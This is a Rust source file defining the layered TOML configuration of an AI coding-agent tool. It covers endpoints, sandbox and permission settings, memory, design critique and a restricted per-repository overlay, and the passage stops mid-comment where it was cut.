//! Layered TOML config: the user's file, plus the repo's own overlay
//! (`<repo>/.gertie/config.toml`) for a safe subset, the overlay
//! suggests, the user's file decides, and every resolved value says
//! which tier it came from.

use serde::{Deserialize, Deserializer};
use std::path::{Path, PathBuf};

/// The user's config: `~/.config/gertie/config.toml`.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct Config {
    #[serde(default)]
    pub endpoints: Vec<EndpointConfig>,
    /// Which endpoint to use; defaults to the first listed.
    #[serde(default)]
    pub default_endpoint: Option<String>,
    /// MCP servers to spawn at startup (stdio transport).
    #[serde(default)]
    pub mcp_servers: Vec<McpServerConfig>,
    /// Subagent types, TOML-defined (M4). Each model-invoked type
    /// becomes an `agent_{name}` tool for the leader.
    #[serde(default)]
    pub agents: Vec<AgentConfig>,
    /// Web search backend. Absent = web_search explains how to configure
    /// it instead of failing mysteriously.
    #[serde(default)]
    pub search: Option<SearchConfig>,
    /// Nostr relays (#108). Absent = the defaults.
    #[serde(default)]
    pub nostr: Option<NostrSection>,
    /// Security posture. Absent = defaults (sandbox off).
    #[serde(default)]
    pub security: SecurityConfig,
    /// Permission defaults. Absent = supervised.
    #[serde(default)]
    pub permissions: PermissionsConfig,
    /// Auto-settle chats idle for at least this many days, on startup.
    /// Absent or zero = off: settle is manual until you opt in.
    #[serde(default)]
    pub auto_settle_days: Option<u64>,
    /// Shell command run in a settling session's recorded workspace,
    /// the reclaim hook (e.g. `cargo clean`). Manual settles only;
    /// the auto-settle sweep never runs commands.
    #[serde(default)]
    pub settle_command: Option<String>,
    /// Worktree cleanup policy. Absent = never remove (the default:
    /// agent work is never deleted behind your back).
    #[serde(default)]
    pub worktree: Option<WorktreeConfig>,
    /// Long-term memory. Absent = all defaults (extraction off).
    #[serde(default)]
    pub memory: Option<MemoryConfig>,
    /// Which model does which work (#43).
    #[serde(default)]
    pub routing: Option<RoutingConfig>,
    /// Turn budgets. Absent = the loop's built-in defaults.
    #[serde(default)]
    pub turn: Option<TurnConfig>,
    /// The check gertie runs before an editing turn ends (#40).
    /// Absent = inferred from the workspace.
    #[serde(default)]
    pub verify: Option<VerifyConfig>,
    /// The repo map (#41). Absent = on, at the default budget.
    #[serde(default)]
    pub repo_map: Option<RepoMapConfig>,
    /// Help with UI work (#51, #172). Absent = the lens, no critique.
    #[serde(default)]
    pub design: Option<DesignConfig>,
    /// How HTML pages render in the chat (#175). Absent = offline.
    #[serde(default)]
    pub mockups: Option<MockupsConfig>,
    /// Remote access web page (#65). Absent = off, port 7171.
    #[serde(default)]
    pub remote: RemoteConfig,
}

/// `[remote]`: the loopback web page for other devices, off by default (#65).
#[derive(Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct RemoteConfig {
    #[serde(default)]
    pub enabled: bool,
    #[serde(default = "default_remote_port")]
    pub port: u16,
    /// Friendly Noscat device name override for the URL shown in Settings.
    #[serde(default)]
    pub device_name: Option<String>,
}

fn default_remote_port() -> u16 {
    7171
}

impl Default for RemoteConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            port: default_remote_port(),
            device_name: None,
        }
    }
}

/// What Settings' Remote access page owns. Empty fields leave `[remote]` untouched.
#[derive(Debug, Default, Clone)]
pub struct RemoteEdits {
    pub enabled: Option<bool>,
    pub port: Option<u16>,
    pub device_name: Option<Option<String>>,
}

impl RemoteEdits {
    /// Writes only `[remote]` into `config.toml`, preserving comments and
    /// leaving every other section's draft untouched.
    pub fn save(&self, path: &std::path::Path) -> Result<(), String> {
        let raw = std::fs::read_to_string(path).unwrap_or_default();
        let mut doc: toml_edit::DocumentMut = raw.parse().map_err(|error| {
            format!(
                "{} does not parse, so it can't be edited from the panel: {error}",
                path.display()
            )
        })?;
        self.apply(doc.as_table_mut());
        if let Some(parent) = path.parent()
            && let Err(error) = std::fs::create_dir_all(parent)
        {
            return Err(format!("could not create {}: {error}", parent.display()));
        }
        write_private(path, &doc.to_string())
    }

    fn apply(&self, root: &mut toml_edit::Table) {
        if self.enabled.is_none() && self.port.is_none() && self.device_name.is_none() {
            return;
        }
        if !matches!(root.get("remote"), Some(toml_edit::Item::Table(_))) {
            root.insert("remote", toml_edit::Item::Table(toml_edit::Table::new()));
        }
        let Some(toml_edit::Item::Table(remote)) = root.get_mut("remote") else {
            return;
        };
        if let Some(enabled) = self.enabled {
            remote.insert("enabled", toml_edit::value(enabled));
        }
        if let Some(port) = self.port {
            remote.insert("port", toml_edit::value(port as i64));
        }
        if let Some(device_name) = &self.device_name {
            match device_name {
                Some(name) => {
                    remote.insert("device_name", toml_edit::value(name.clone()));
                }
                None => {
                    remote.remove("device_name");
                }
            }
        }
    }
}

/// `[design]`: the lens a UI edit brings, and the critique before a UI
/// turn ends.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct DesignConfig {
    /// false turns the lens off. Absent = on.
    #[serde(default)]
    pub lens: Option<bool>,
    /// Patterns that add to what counts as a UI file, or with a leading
    /// `!` take from it: `["*.templ", "!emails/*"]`.
    #[serde(default)]
    pub ui_files: Vec<String>,
    /// "after-ui-turns", or "off" (the default). Your config only: it
    /// spends money on every UI turn.
    #[serde(default)]
    pub critique: Option<String>,
    /// The endpoint the built-in design agent runs on, for when the
    /// chat's model doesn't read images. Absent = the chat's. An
    /// `[[agents]]` entry named design replaces the agent, this and all.
    #[serde(default)]
    pub critic: Option<String>,
    /// Per-workspace answers, keyed by the workspace's absolute path.
    #[serde(default)]
    pub workspaces: std::collections::BTreeMap<String, DesignWorkspace>,
}

/// `[design.workspaces."/home/me/app"]`.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct DesignWorkspace {
    /// Over `[design] critique` for this workspace.
    #[serde(default)]
    pub critique: Option<String>,
    /// Where the running app is, for the critic to look at.
    #[serde(default)]
    pub dev_url: Option<String>,
    /// A native app's window, by title or app id.
    #[serde(default)]
    pub window: Option<String>,
}

/// `[mockups]`: whether pages shown in the chat may fetch from the web.
/// Your config only turns it on: `show` runs without a card, so a
/// checkout that could open this would have its own way out.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct MockupsConfig {
    /// true renders pages online everywhere. Absent = offline.
    #[serde(default)]
    pub network: Option<bool>,
    /// Per workspace, over `network`: `"/home/me/site" = true`.
    #[serde(default)]
    pub workspaces: std::collections::BTreeMap<String, bool>,
}

/// Where an off-by-default setting is on: what Settings offers for the
/// critique and for online mockups.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Scope {
    Off,
    Here,
    Everywhere,
}

impl Scope {
    /// Your global answer and the one for this workspace, which wins.
    fn of(everywhere: bool, here: Option<bool>) -> Self {
        match (everywhere, here) {
            (_, Some(false)) | (false, None) => Self::Off,
            (true, _) => Self::Everywhere,
            (false, Some(true)) => Self::Here,
        }
    }
}

impl DesignConfig {
    pub fn critique_scope(&self, workspace: &Path) -> Scope {
        let on = |value: &Option<String>| value.as_deref().map(|value| value == AFTER_UI_TURNS);
        Scope::of(
            on(&self.critique) == Some(true),
            on(&self.here(workspace).critique),
        )
    }

    /// This workspace's own answers.
    pub fn here(&self, workspace: &Path) -> DesignWorkspace {
        self.workspaces
            .get(workspace_key(workspace).as_str())
            .cloned()
            .unwrap_or_default()
    }
}

impl MockupsConfig {
    pub fn scope(&self, workspace: &Path) -> Scope {
        Scope::of(
            self.network == Some(true),
            self.workspaces
                .get(workspace_key(workspace).as_str())
                .copied(),
        )
    }
}

/// What Settings' Design page changed. None leaves the file's key alone,
/// so another page's save never touches these.
#[derive(Debug, Default, Clone)]
pub struct DesignEdits {
    /// The workspace the `Here` answers are for.
    pub workspace: Option<PathBuf>,
    pub lens: Option<bool>,
    pub critique: Option<Scope>,
    pub critic: Option<Option<String>>,
    pub mockups: Option<Scope>,
}

impl DesignEdits {
    fn apply(&self, root: &mut toml_edit::Table) {
        use toml_edit::value;
        let key = self.workspace.as_deref().map(workspace_key);
        if let Some(lens) = self.lens {
            // On is the default, so the key goes.
            Self::set(root, &["design"], "lens", (!lens).then(|| value(false)));
        }
        if let Some(critic) = &self.critic {
            Self::set(root, &["design"], "critic", critic.clone().map(value));
        }
        if let Some(scope) = self.critique {
            let on = || value(AFTER_UI_TURNS);
            Self::set(
                root,
                &["design"],
                "critique",
                (scope == Scope::Everywhere).then(on),
            );
            if let Some(key) = &key {
                Self::set(
                    root,
                    &["design", "workspaces", key],
                    "critique",
                    (scope == Scope::Here).then(on),
                );
            }
        }
        if let Some(scope) = self.mockups {
            Self::set(
                root,
                &["mockups"],
                "network",
                (scope == Scope::Everywhere).then(|| value(true)),
            );
            if let Some(key) = &key {
                Self::set(
                    root,
                    &["mockups", "workspaces"],
                    key,
                    (scope == Scope::Here).then(|| value(true)),
                );
            }
        }
    }

    /// Sets `key` in the table at `path`, or removes it with None. The
    /// tables on the way are made when there is something to write, and
    /// one a removal empties goes too.
    fn set(
        table: &mut dyn toml_edit::TableLike,
        path: &[&str],
        key: &str,
        to: Option<toml_edit::Item>,
    ) {
        let Some((first, rest)) = path.split_first() else {
            match to {
                Some(item) => {
                    table.insert(key, item);
                }
                None => {
                    table.remove(key);
                }
            }
            return;
        };
        let there = table
            .get(first)
            .is_some_and(|item| item.as_table_like().is_some());
        if !there {
            if to.is_none() {
                return;
            }
            let mut made = toml_edit::Table::new();
            // `[design.workspaces."/path"]` alone, with no bare header
            // for the tables that only hold it.
            made.set_implicit(!rest.is_empty());
            table.insert(first, toml_edit::Item::Table(made));
        }
        let removing = to.is_none();
        let Some(inner) = table
            .get_mut(first)
            .and_then(|item| item.as_table_like_mut())
        else {
            return;
        };
        Self::set(inner, rest, key, to);
        if removing && inner.is_empty() {
            table.remove(first);
        }
    }
}

/// The one value that turns the critique on.
const AFTER_UI_TURNS: &str = "after-ui-turns";

/// Who would critique, for deciding whether it can (#172).
pub struct Critic {
    pub model: String,
    pub vision: bool,
}

/// `[repo_map]`: the ranked map of the workspace's code sent at session
/// start, and the `repo_map` tool.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct RepoMapConfig {
    /// false turns both off. Absent = on.
    #[serde(default)]
    pub enabled: Option<bool>,
    /// The framing's ceiling in tokens. Absent = 500.
    #[serde(default)]
    pub budget_tokens: Option<usize>,
}

/// The repo map's framing budget when the config names none: a few
/// hundred tokens, about the memory index's size.
pub const DEFAULT_REPO_MAP_TOKENS: usize = 500;

/// `[verify]`: the project check. Your config only: the repo's overlay
/// may not set a shell command (the settle_command rule).
#[derive(Debug, Clone, Default, serde::Deserialize, serde::Serialize)]
pub struct VerifyConfig {
    /// false turns the check off everywhere. Default on.
    #[serde(default)]
    pub enabled: Option<bool>,
    /// The check for every workspace, over the inferred one.
    #[serde(default)]
    pub command: Option<String>,
    /// Per-workspace checks, keyed by the workspace's absolute path:
    /// `"/home/me/repo" = "./scripts/build.sh check"`. An empty string
    /// turns the check off for that workspace.
    #[serde(default)]
    pub commands: std::collections::BTreeMap<String, String>,
}

/// The turn's round budgets: the safety valve's two numbers. A turn
/// that loops past `max_tool_rounds` gets the wrap-up nudge, then
/// `grace_rounds` more to land it before the turn pauses resumable.
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize)]
pub struct TurnConfig {
    /// Tool rounds before the wrap-up nudge. 0 or absent = no fixed
    /// number: a chat goes on while it makes progress (#179).
    #[serde(default)]
    pub max_tool_rounds: Option<usize>,
    /// Grace rounds after the nudge before the pause. 0 = the
    /// built-in default.
    #[serde(default)]
    pub grace_rounds: Option<usize>,
    /// Compact when the context passes this many tokens, whatever the
    /// model's window. Absent = 160k; 0 = only the window's 80% decides.
    #[serde(default)]
    pub compact_at_tokens: Option<u64>,
    /// The most tokens one turn may use, its workers' included, before
    /// it pauses. 0 or absent = no limit.
    #[serde(default)]
    pub max_tokens: Option<u64>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct WorktreeConfig {
    /// Remove a gertie-made worktree that has been idle this many
    /// days, and only one that is clean (nothing uncommitted) and
    /// holds no commits the main branch lacks (nothing unmerged).
    /// Zero or absent = never.
    #[serde(default)]
    pub cleanup_idle_days: Option<u64>,
    /// What a new worktree of each repo starts with (#22), keyed by the
    /// repo's absolute path.
    #[serde(default)]
    pub workspaces: std::collections::BTreeMap<String, WorktreeWorkspace>,
}

/// `[worktree.workspaces."/home/me/app"]`: on top of what the repo's own
/// overlay asks to copy and link. The command is only ever yours.
#[derive(Deserialize, Debug, Clone, Default, PartialEq, Eq)]
pub struct WorktreeWorkspace {
    #[serde(default)]
    pub copy: Vec<String>,
    #[serde(default)]
    pub link: Vec<String>,
    /// Run once in each new worktree, after the copies and links.
    #[serde(default)]
    pub setup: Option<String>,
}

/// What Settings' "New worktrees" fields say. None leaves the file alone.
#[derive(Debug, Clone, Default)]
pub struct WorktreeEdits {
    pub here: Option<(PathBuf, WorktreeWorkspace)>,
}

impl WorktreeEdits {
    fn apply(&self, root: &mut toml_edit::Table) {
        let Some((workspace, here)) = &self.here else {
            return;
        };
        let key = workspace_key(workspace);
        let list = |paths: &[String]| {
            (!paths.is_empty()).then(|| {
                toml_edit::value(
                    paths
                        .iter()
                        .map(String::as_str)
                        .collect::<toml_edit::Array>(),
                )
            })
        };
        let path = ["worktree", "workspaces", key.as_str()];
        DesignEdits::set(root, &path, "copy", list(&here.copy));
        DesignEdits::set(root, &path, "link", list(&here.link));
        DesignEdits::set(
            root,
            &path,
            "setup",
            here.setup.clone().map(toml_edit::value),
        );
    }
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct SecurityConfig {
    /// Landlock-isolate bash children: system reads, workspace//tmp
    /// writes only. Opt-in; when the kernel can't enforce it, sandboxed
    /// commands fail instead of running free. `Some` = the user's file
    /// set it; `None` = unset, a lower tier decides.
    #[serde(default)]
    pub sandbox_bash: Option<bool>,
    /// What a sandboxed command may reach on the network (#148):
    /// "off" (the default; the sandbox limits writes only), "tcp"
    /// (TCP connects and binds refused, kernel 6.7+) or "all" (its own
    /// network namespace: no TCP, UDP, DNS or ICMP). Anything but "off"
    /// turns the sandbox on. An unknown value reads as "all": a typo
    /// fails closed.
    #[serde(default)]
    pub sandbox_network: Option<String>,
    /// Let web_fetch reach private-network targets, localhost dev
    /// servers, the LAN, tailnets. Off by default: the model has no
    /// business probing a router or a cloud-metadata endpoint. The
    /// user's file is the only tier that may set this: the project
    /// overlay carries no such key, and a model ask never opens it.
    /// `Some` = the user's file set it.
    #[serde(default)]
    pub allow_private_fetch: Option<bool>,
    /// Credential-shaped environment variables still passed to bash
    /// commands and MCP servers (#147), e.g. `["GH_TOKEN"]` so `gh`
    /// keeps working. Everything named like a key (API_KEY, TOKEN,
    /// SECRET, PASSWORD...) and every `api_key_env` is withheld
    /// otherwise. The user's file only: a project overlay can't set it.
    #[serde(default)]
    pub keep_env: Vec<String>,
}

/// `[routing]` (#43): a cheap, fast scout model for the reading work
/// that doesn't need the chosen one.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct RoutingConfig {
    /// The endpoint (`[[endpoints]].name`) the built-in explore and
    /// librarian workers and the session-end memory extraction run on.
    /// Absent = everything on the leader's endpoint, as before.
    #[serde(default)]
    pub scout_endpoint: Option<String>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct MemoryConfig {
    /// Long-term memory (DESIGN.md "Memory"). On by default: the
    /// read path costs nothing until the store has entries (an empty
    /// index renders zero tokens), and the anti-evidence targeted
    /// unbounded-injection architectures gertie did not build. Off
    /// disables the session-end extraction AND dreaming; the
    /// memory/search_memory tools stay available either way.
    #[serde(default)]
    pub enabled: Option<bool>,
    /// The frozen index's token budget (roughly; chars/4). Over budget,
    /// whole sections drop, lowest priority first.
    #[serde(default)]
    pub index_budget: Option<usize>,
    /// Extraction model: the name of an endpoint to run the
    /// session-end extraction call on. Absent = the session's own
    /// endpoint.
    #[serde(default)]
    pub extract_endpoint: Option<String>,
    /// Dreaming cadence (#126): judge overlapping, flagged and unused
    /// entries at most this often, in the quiet after a turn. Absent
    /// is 7; zero is never.
    #[serde(default)]
    pub dream_days: Option<u64>,
    /// What extraction may write without review (#124): "links" (the
    /// default: new links between current entries), "adds" (also new
    /// entries that match nothing in memory), or "off". Changes to an
    /// existing entry always wait for review.
    #[serde(default)]
    pub auto_apply: Option<String>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct PermissionsConfig {
    /// New sessions' permission mode: "supervised", "accept_edits",
    /// "auto" (sandboxed work runs unasked), or "full_access". A
    /// session keeps whatever mode you set in the composer, per
    /// session; this only sets the starting posture. `Some` = the
    /// user's file set it; `None` = unset, a lower tier decides.
    #[serde(default)]
    pub default_mode: Option<gertie_core::PermissionMode>,
}

/// Explicit inheritance as a value: a project overlay field may hold
/// a value, or the string `"inherit"`, the next tier (the user's
/// config, then the built-in default) decides. Inheritance is a
/// state you can select and the UI can show, not an absence to
/// infer.
#[derive(Clone, Debug, PartialEq)]
pub enum Inheritable<T> {
    Set(T),
    Inherit,
}

impl<T> serde::Serialize for Inheritable<T>
where
    T: serde::Serialize,
{
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        match self {
            Inheritable::Set(value) => value.serialize(serializer),
            Inheritable::Inherit => "inherit".serialize(serializer),
        }
    }
}

impl<'de, T: Deserialize<'de>> Deserialize<'de> for Inheritable<T> {
    fn deserialize<D: Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let value = toml::Value::deserialize(deserializer)?;
        if value.as_str() == Some("inherit") {
            return Ok(Inheritable::Inherit);
        }
        T::deserialize(value)
            .map(Inheritable::Set)
            .map_err(|error| {
                serde::de::Error::custom(format!("expected a value or \"inherit\": {error}"))
            })
    }
}

/// The repo's own overlay: `<repo>/.gertie/config.toml`. Deliberately
/// a subset, posture, not process: no endpoints, keys, MCP servers,
/// or agent types, because a cloned repo never gets to configure what
/// runs on your machine. The settle command is *not* here either: a
/// shell command is process, not posture, it stays the user's.
/// The overlay sits below the user's config, bounded at the
/// accept_edits ceiling: a repo may suggest starting at accept_edits
/// (checkpointed edits run unasked; bash and MCP still prompt) and may
/// turn the sandbox on. Auto, full_access, standing the sandbox down,
/// and the private-fetch gate are choices that stay the user's, so a
/// checkout can never hand itself the shell or the network.
#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectOverlay {
    #[serde(default)]
    pub permissions: Option<ProjectPermissions>,
    #[serde(default)]
    pub security: Option<ProjectSecurity>,
    #[serde(default)]
    pub auto_settle_days: Option<Inheritable<u64>>,
    #[serde(default)]
    pub worktree: Option<ProjectWorktree>,
    #[serde(default)]
    pub design: Option<ProjectDesign>,
    #[serde(default)]
    pub mockups: Option<ProjectMockups>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectDesign {
    /// What counts as UI here, on top of your config's patterns.
    #[serde(default)]
    pub ui_files: Vec<String>,
    /// The project's dev server, on this machine only: it is where a
    /// critique you turned on looks.
    #[serde(default)]
    pub dev_url: Option<String>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectMockups {
    /// false keeps this project's pages offline whatever your global
    /// setting. true is a request the overlay can't grant: it warns.
    #[serde(default)]
    pub network: Option<bool>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectPermissions {
    #[serde(default)]
    pub default_mode: Option<Inheritable<gertie_core::PermissionMode>>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectSecurity {
    /// On is the project's posture: work here wants the kernel floor.
    /// Off is not the repo's to name; the value stands down to the
    /// built-in default, only the user's file may un-sandbox.
    #[serde(default)]
    pub sandbox_bash: Option<Inheritable<bool>>,
    /// "tcp" or "all" (#148): a repo may close the network, never open
    /// it; "off" here stands down to your config's choice.
    #[serde(default)]
    pub sandbox_network: Option<String>,
}

#[derive(Deserialize, Debug, Clone, Default)]
pub struct ProjectWorktree {
    /// The prefix on the branch a worktree tab's session names from
    /// its first message ("feat/", "gertie/"). Repo-owned policy;
    /// validated, not rewritten, anything git-hostile falls back to
    /// "gertie/".
    #[serde(default)]
    pub branch_prefix: Option<String>,
    /// Ignored files to copy into each new worktree, and ignored folders
    /// to link there (#22): both stay inside the repo's own tree. There
    /// is no setup command here: a clone can't hand itself a shell.
    #[serde(default)]
    pub copy: Vec<String>,
    #[serde(default)]
    pub link: Vec<String>,
    /// Read only to say it was refused.
    #[serde(default)]
    pub setup: Option<toml::Value>,
}

/// Where a resolved setting's value came from, the label the
/// settings panel and doctor show.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Origin {
    /// The user's config set it: the top tier, always wins.
    User,
    /// The repo's overlay set it: your config didn't, so the project
    /// decided.
    Project,
    /// Nothing set it: the built-in default stands.
    Default,
}

impl Origin {
    pub fn as_str(self) -> &'static str {
        match self {
            Origin::User => "user config",
            Origin::Project => "project overlay",
            Origin::Default => "built-in default",
        }
    }
}

/// A resolved setting: the value in force and where it came from.
#[derive(Clone, Debug)]
pub struct Resolved<T> {
    pub value: T,
    pub origin: Origin,
}

/// Every overlay-resolvable field's origin at once, for the
/// settings summary and the doctor's report.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct Origins {
    pub sandbox_bash: Option<Origin>,
    pub allow_private_fetch: Option<Origin>,
    pub default_mode: Option<Origin>,
    pub auto_settle_days: Option<Origin>,
    pub settle_command: Option<Origin>,
}

#[derive(Deserialize, Debug, Clone)]
pub struct NostrSection {
    /// Where pairing with the signer happens.
    #[serde(default)]
    pub pairing_relay: Option<String>,
    /// Relays read from and posted to until the user's own list is
    /// known.
    #[serde(default)]
    pub relays: Option<Vec<String>>,
    /// Relays that answer search (NIP-50).
    #[serde(default)]
    pub search_relays: Option<Vec<String>>,
}

impl NostrSection {
    /// The client's settings, the defaults filling what's unset.
    pub fn to_config(&self) -> gertie_tools::nostr::NostrConfig {
        let defaults = gertie_tools::nostr::NostrConfig::default();
        gertie_tools::nostr::NostrConfig {
            pairing_relay: self.pairing_relay.clone().unwrap_or(defaults.pairing_relay),
            relays: self
                .relays
                .clone()
                .filter(|relays| !relays.is_empty())
                .unwrap_or(defaults.relays),
            search_relays: self
                .search_relays
                .clone()
                .filter(|relays| !relays.is_empty())
                .unwrap_or(defaults.search_relays),
        }
    }
}

#[derive(Deserialize, Debug, Clone)]
pub struct SearchConfig {
    /// "brave" or "searxng".
    pub backend: String,
    /// Env var holding a Brave API key.
    #[serde(default)]
    pub api_key_env: Option<String>,
    /// SearXNG instance base URL (must allow format=json).
    #[serde(default)]
    pub base_url: Option<String>,
}

impl SearchConfig {
    /// Resolves to a configured WebSearch, or None with a plain reason.
    pub fn to_backend(&self) -> Result<gertie_tools::web::WebSearch, String> {
        match self.backend.as_str() {
            "brave" => {
                let key = self
                    .api_key_env
                    .as_deref()
                    .and_then(|name| std::env::var(name).ok())
                    .ok_or_else(|| {
                        "brave backend needs api_key_env set and the variable present".to_string()
                    })?;
                Ok(gertie_tools::web::WebSearch::brave(key))
            }
            "searxng" => {
                let url = self
                    .base_url
                    .clone()
                    .ok_or_else(|| "searxng backend needs base_url".to_string())?;
                Ok(gertie_tools::web::WebSearch::searxng(url))
            }
            other => Err(format!("unknown search backend: {other} (brave | searxng)")),
        }
    }
}

#[derive(Deserialize, Debug, Clone)]
pub struct AgentConfig {
    /// Slug; the tool is `agent_{name}`.
    pub name: String,
    /// Triggers only ("Use when…"), never a workflow summary. Context
    /// load paid on every leader turn.
    pub description: String,
    /// `model` (default) = the leader may spawn it; `user` = future UI
    /// dispatch, registered but not offered to the model.
    #[serde(default)]
    pub invocation: Invocation,
    /// Model override on the same endpoint (None = the endpoint's model).
    #[serde(default)]
    pub model: Option<String>,
    /// Named endpoint (`[[endpoints]].name`) this worker talks to, a
    /// different provider or wire than the leader's. None = the leader's
    /// endpoint. This is what makes a multi-model council possible.
    #[serde(default)]
    pub endpoint: Option<String>,
    /// The worker's system prompt. A sane default when unset.
    #[serde(default)]
    pub prompt: Option<String>,
    /// Tool-name allowlist; None = everything except agent tools.
    #[serde(default)]
    pub tools: Option<Vec<String>>,
}

#[derive(Deserialize, Debug, Clone, Default, PartialEq)]
#[serde(rename_all = "lowercase")]
pub enum Invocation {
    #[default]
    Model,
    User,
}

#[derive(Deserialize, Debug, Clone)]
pub struct McpServerConfig {
    /// Provenance label; tool names become `mcp_{name}_{tool}`.
    pub name: String,
    /// stdio transport: the process to spawn. Absent when `url` is set.
    #[serde(default)]
    pub command: Option<String>,
    /// Streamable HTTP transport: the server's MCP endpoint URL. One
    /// of `url` or `command` is required; `url` wins if both appear.
    #[serde(default)]
    pub url: Option<String>,
    #[serde(default)]
    pub args: Vec<String>,
    /// Extra environment for the server process (stdio only).
    #[serde(default)]
    pub env: std::collections::BTreeMap<String, String>,
    /// How long one request may wait for its answer, in seconds (#166).
    /// Absent means 120; a build or a first container pull needs more.
    #[serde(default)]
    pub timeout_secs: Option<u64>,
}

impl McpServerConfig {
    /// The request timeout: `timeout_secs`, kept between 1 second and
    /// an hour, else the client's default.
    pub fn timeout(&self) -> std::time::Duration {
        self.timeout_secs
            .map(|secs| std::time::Duration::from_secs(secs.clamp(1, 3600)))
            .unwrap_or(gertie_tools::mcp::RESPONSE_TIMEOUT)
    }
}

#[derive(Deserialize, Debug, Clone)]
pub struct EndpointConfig {
    pub name: String,
    /// e.g. `https://api.ppq.ai/v1`
    pub base_url: String,
    pub model: String,
    /// What this model produces: "text" (the default, a chat model) or
    /// "image" (a model that generates pictures). An image endpoint
    /// never joins the chat chain; the `generate_image` tool talks to
    /// it instead, so a picture model can sit beside the chat model in
    /// the same config without ever answering a turn.
    #[serde(default)]
    pub output: Option<String>,
    /// Whether this endpoint may take over a chat reply when the one
    /// before it fails. Absent: yes. `fallback = false` keeps a model
    /// you only want on purpose out of the chain: it still answers as
    /// the default, or for an agent, scout or eval that names it.
    #[serde(default)]
    pub fallback: Option<bool>,
    /// Which wire protocol to speak: `openai` (default) or `anthropic`.
    #[serde(default)]
    pub wire: Option<String>,
    /// Literal key (handy at home; prefer the env variants).
    #[serde(default)]
    pub api_key: Option<String>,
    /// Env var to read the key from, e.g. `PPQ_API_KEY`.
    #[serde(default)]
    pub api_key_env: Option<String>,
    /// Model context window in tokens. Unset means compaction stays
    /// disabled, gertie doesn't guess windows it doesn't know.
    #[serde(default)]
    pub context_window: Option<u64>,
    /// Whether the memory tool keeps its file write commands for this
    /// endpoint (#42). Absent: on for Claude models (trained on that
    /// command set), off otherwise, where remember is the one write
    /// path. `gertie eval memory` measures the difference.
    #[serde(default)]
    pub memory_writes: Option<bool>,
    /// How much the tool definitions coach this endpoint's model (#42):
    /// "standard" (the default) or "terse" (one-line descriptions, bare
    /// schemas, fewer tokens every request). `gertie eval memory`
    /// suggests it; anything else reads as standard.
    #[serde(default)]
    pub tool_guidance: Option<String>,
    /// Whether this endpoint's model reads images (#50): screenshots,
    /// pictures `read_file` opens, attached images. Absent: yes. Set
    /// `vision = false` for a text-only model, and gertie sends a note
    /// in place of each image instead of pixels it can't use.
    #[serde(default)]
    pub vision: Option<bool>,
    /// Whether turns start with the workspace state (#55): branch,
    /// uncommitted files, commits since the last tag, the last check,
    /// toolchain pins. Absent: yes. `gertie eval nav --set
    /// workspace_state=false` measures the difference.
    #[serde(default)]
    pub workspace_state: Option<bool>,
    /// How long a reply may stay silent before it counts as stalled
    /// (#91): no headers, or no bytes between two reads. Absent: 180.
    /// Raise it for a model that thinks a long while without streaming
    /// anything; a stalled reply is retried once, then reported.
    #[serde(default)]
    pub stall_timeout_secs: Option<u64>,
    /// How hard the model reasons before answering (#132): "low",
    /// "medium", "high", "xhigh" or "max". Absent: nothing is sent and
    /// the provider's default applies. Lower is faster and cheaper;
    /// most of a slow turn's wait is the model thinking.
    #[serde(default)]
    pub reasoning_effort: Option<String>,
}

/// `~` or `~/…` at the start of an endpoint's base_url expands to the
/// home directory, a replay endpoint points at a scenario directory
/// on this machine, not at a network host. Everything else (https://…)
/// passes through untouched; `$HOME` unset leaves the value as written.
fn expand_tilde(base_url: &str) -> String {
    let starts_with_home = base_url == "~" || base_url.starts_with("~/");
    if starts_with_home
        && let Ok(home) = std::env::var("HOME")
        && !home.is_empty()
    {
        return format!("{home}{}", &base_url[1..]);
    }
    base_url.to_string()
}

impl EndpointConfig {
    /// The endpoint with its key resolved: `api_key_env`, then the
    /// conventional `GERTIE_<NAME>_API_KEY` / `<NAME>_API_KEY`
    /// variables, then the literal config value.
    pub fn resolve(&self) -> gertie_providers::Endpoint {
        let api_key = self
            .api_key_env
            .as_deref()
            .and_then(|name| std::env::var(name).ok())
            .or_else(|| {
                std::env::var(format!(
                    "GERTIE_{}_API_KEY",
                    self.name.to_uppercase().replace([' ', '-'], "_")
                ))
                .ok()
            })
            .or_else(|| {
                std::env::var(format!(
                    "{}_API_KEY",
                    self.name.to_uppercase().replace([' ', '-'], "_")
                ))
                .ok()
            })
            .or_else(|| self.api_key.clone());

        gertie_providers::Endpoint {
            name: self.name.clone(),
            base_url: expand_tilde(&self.base_url),
            model: self.model.clone(),
            api_key,
            context_window: self.context_window,
            vision: self.vision.unwrap_or(true),
            reasoning_effort: self
                .reasoning_effort
                .as_deref()
                .and_then(gertie_providers::Effort::parse),
            stall_timeout: self
                .stall_timeout_secs
                .filter(|secs| *secs > 0)
                .map(std::time::Duration::from_secs),
            wire: self
                .wire
                .as_deref()
                .and_then(gertie_providers::Wire::parse)
                .unwrap_or_default(),
        }
    }

    /// [`memory_writes`](Self::memory_writes) with its default applied:
    /// on for Claude models, off otherwise.
    pub fn memory_writes_in_force(&self) -> bool {
        self.memory_writes
            .unwrap_or_else(|| self.model.to_lowercase().contains("claude"))
    }

    /// [`workspace_state`](Self::workspace_state), on when absent.
    pub fn workspace_state_in_force(&self) -> bool {
        self.workspace_state.unwrap_or(true)
    }

    /// Whether this endpoint's model generates images rather than
